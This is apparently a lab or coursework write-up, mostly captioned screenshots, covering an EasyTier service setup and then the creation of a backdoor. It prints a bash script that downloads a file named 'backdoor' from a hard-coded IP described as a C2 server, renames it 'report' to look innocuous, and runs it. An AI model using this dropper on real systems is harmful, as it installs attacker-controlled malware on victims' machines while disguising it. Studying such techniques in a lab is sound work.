<img src="https://github.com/user-attachments/assets/6ca783ab-fbd0-488b-b474-e05df3afd0e8" alt="image" />
Image showing part 1 requirements, obtaining christopher-lavalette-easyteir.service and moving it to the correct path

<img width="2547" height="780" alt="image" src="https://github.com/user-attachments/assets/ae56cfc4-3675-47a4-889f-48c762b9464d" />
Image showing the two easytier-cli peers

Part 2
<img width="1855" height="921" alt="image" src="https://github.com/user-attachments/assets/a255a170-6841-4c2b-9c4e-6f13cf56e03b" />
Screenshot showing the creation of backdoor 

<img width="558" height="334" alt="image" src="https://github.com/user-attachments/assets/a3687d24-1578-4316-9e8d-99d89dc2b937" />

```bash

#!/bin/bash

echo "[+] Downloading report..."
wget http://184.171.154.63:8080/backdoor -O report

if [ $? -eq 0 ]; then
    echo "[+] Download complete."
    chmod +x report
    echo "[+] Opening report..."
    ./report
else
    echo "[-] Download failed."
fi

```
The "download.sh" script that downloads the file hosted on the C2 server called "backdoor" and renames it to "report" on the container.


<img width="1553" height="772" alt="image" src="https://github.com/user-attachments/assets/d785f0b1-9e4e-4a27-8901-bb85bb9c501b" />

<img width="579" height="381" alt="image" src="https://github.com/user-attachments/assets/4144d4e6-8ab4-4c7e-96fe-106015ba827d" />

